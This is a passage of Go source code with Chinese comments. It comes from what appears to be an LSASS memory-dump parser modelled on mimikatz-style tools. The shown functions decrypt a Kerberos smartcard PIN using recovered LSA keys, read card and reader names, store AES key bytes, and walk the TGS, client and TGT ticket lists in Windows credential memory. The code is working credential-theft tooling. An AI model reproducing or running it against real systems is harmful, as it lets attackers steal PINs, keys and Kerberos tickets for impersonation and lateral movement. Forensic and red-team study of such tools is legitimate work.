			cred.AES128 = keyBytes
		case size <= 32:
			cred.AES256 = keyBytes
		}
	}
}

// parseKerberosCard 解析 SmartcardInfos（PIN 与 cardinfo）。
func parseKerberosCard(r *lsassReader, keys *lsaKeys, ptr uint64, cred *KerberosCred) {
	// KIWI_KERBEROS_CSP_INFOS_10。
	r.move(ptr)
	pinCode, ok := r.readUnicodeString()
	if !ok {
		return
	}
	r.readUint()   // unk0
	r.readUint()   // unk1
	r.readUint()   // CertificateInfos
	r.readUint()   // unk2
	r.readUint()   // unkData
	r.readUint32() // Flags
	r.readUint32() // unkFlags
	r.readUint()   // unk3
	cspLen, ok := r.readUint32()
	if !ok {
		return
	}
	if pinCode.length != 0 {
		if enc, ok := r.readMaxData(pinCode); ok {
			cred.PIN, cred.PINRaw = keys.decryptPassword(r, enc, false, 0)
		}
	}
	if cspLen == 0 {
		return
	}
	// KERB_SMARTCARD_CSP_INFO（对齐参考实现，无额外 align）。
	pos := r.tell()
	_, ok = r.readUint32() // MessageType
	if !ok {
		return
	}
	r.readUint()   // ContextInformation
	r.readUint()   // SpaceHolderForWow64
	r.readUint32() // flags
	r.readUint32() // KeySpec
	cardOff := make([]uint32, 0, 4)
	for i := 0; i < 4; i++ {
		v, ok := r.readUint32()
		if !ok {
			return
		}
		cardOff = append(cardOff, v*2)
	}
	diff := r.tell() - pos
	data, ok := r.readBytes(int(cspLen) - int(diff) + 4)
	if !ok {
		return
	}
	if len(data) == 0 {
		return
	}
	names := []string{"CardName", "ReaderName", "ContainerName", "CSPName"}
	info := map[string]string{}
	for i, off := range cardOff {
		info[names[i]] = readWCharNull(data, int(off))
	}
	cred.CardInfo = info
}

// readWCharNull 从缓冲偏移处读取 UTF-16LE 字符串（对齐 read_wcharnull：
// 遇 3 个连续 \x00 或 255 字节停止）。
func readWCharNull(buf []byte, off int) string {
	if off < 0 || off >= len(buf) {
		return ""
	}
	end := off
	nc := 0
	for i := off; i < len(buf) && i-off < 255; i++ {
		if buf[i] == 0x00 {
			nc++
		} else {
			nc = 0
		}
		if nc == 3 {
			end = i - 2
			break
		}
		end = i + 1
	}
	if end <= off {
		return ""
	}
	s := decodeUTF16LEString(buf[off:end])
	return strings.ReplaceAll(s, "\x00", "")
}

// parseKerberosTickets 遍历三个票据链表。
func parseKerberosTickets(r *lsassReader, build uint32, ls *kerberosSession) []KerberosTicket {
	var tickets []KerberosTicket
	lists := []struct {
		flink uint64
		loc   uint64
		ttype int
	}{
		{ls.tickets1Flink, ls.tickets1Loc, 1}, // TGS
		{ls.tickets2Flink, ls.tickets2Loc, 2}, // CLIENT
		{ls.tickets3Flink, ls.tickets3Loc, 0}, // TGT
	}
	for _, l := range lists {
		flink := l.flink
		// 对齐参考实现：Flink 为 0 或指向自身时跳过。
		if flink == 0 || flink == l.loc || flink == l.loc-4 {
			continue
		}
		listHeadWalk(r, l.loc, flink, func(addr uint64) error {
			if kt := parseKerberosTicket(r, addr, l.ttype, build); kt != nil {
				tickets = append(tickets, *kt)
			}
			return nil
		})
	}
	return tickets
}
